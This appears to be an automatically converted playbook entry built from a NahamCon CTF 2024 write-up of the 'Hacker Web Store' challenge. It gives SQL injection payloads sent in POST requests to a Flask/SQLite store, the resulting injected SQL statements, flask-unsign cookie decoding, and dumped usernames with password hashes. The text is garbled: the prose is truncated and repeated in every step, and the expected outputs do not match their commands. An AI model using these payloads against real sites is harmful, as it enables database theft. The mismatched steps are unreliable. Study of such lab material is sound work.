---
id: challenge-hacker-web-store-7a75bb
name: Hacker Web Store
description: Solved by: @siunam Contributor: @colonneil, @jose.fk 254 solves / 183 points Author: @Jstith Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [hacker web store, sql_injection, nahamcon ctf 2024, hacker, web, store]
tools: [burpsuite, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-c22ba77b557b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Hacker Web Store

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-c22ba77b557b.json` (`TECH-6FE6EB52491346EA`)
**Source validation:** `imported`

## When to use

- Hacker Web Store
- sql_injection
- NahamCon CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th Documented artifact: POST /create/ HTTP/1.1 Host: challenge.nahamcon.com:31903 name=Your+Mum'&price=69&desc=foobar

**Expected:** [...] Server: Werkzeug/3.0.1 Python/3.8.10 [...] Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as; ... ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)] └> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsU

### 2. Enumeration (command 2)

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th Documented artifact: INSERT INTO Products (name, price, desc) VALUES ('Your Mum'', '69', 'foobar');

**Expected:** [...] Server: Werkzeug/3.0.1 Python/3.8.10 [...] Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as; ... ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)] └> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsU

### 3. Enumeration (command 3)

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th Documented artifact: POST /create/ HTTP/1.1 Host: challenge.nahamcon.com:31903 name=Your+Mum&price=69&desc=foobar');--+-

**Expected:** [...] Server: Werkzeug/3.0.1 Python/3.8.10 [...] Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as; ... ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)] └> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsU

### 4. Exploitation

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th Documented artifact: POST /create/ HTTP/1.1 Host: challenge.nahamcon.com:31903 name=Your+Mum&price=69&desc='||(SELECT+sqlite_version()));--+-

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34 James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

### 5. Exploitation (command 2)

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th Documented artifact: INSERT INTO Products (name, price, desc) VALUES ('Your Mum', '69', ''||(SELECT sqlite_version()));-- -');

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34 James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

### 6. Exploitation (command 3)

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th Documented artifact: POST /create/ HTTP/1.1 Host: challenge.nahamcon.com:31903 name=Your+Mum&price=69&desc='||(SELECT+sql+FROM+sqlite_master));--+-

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34 James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
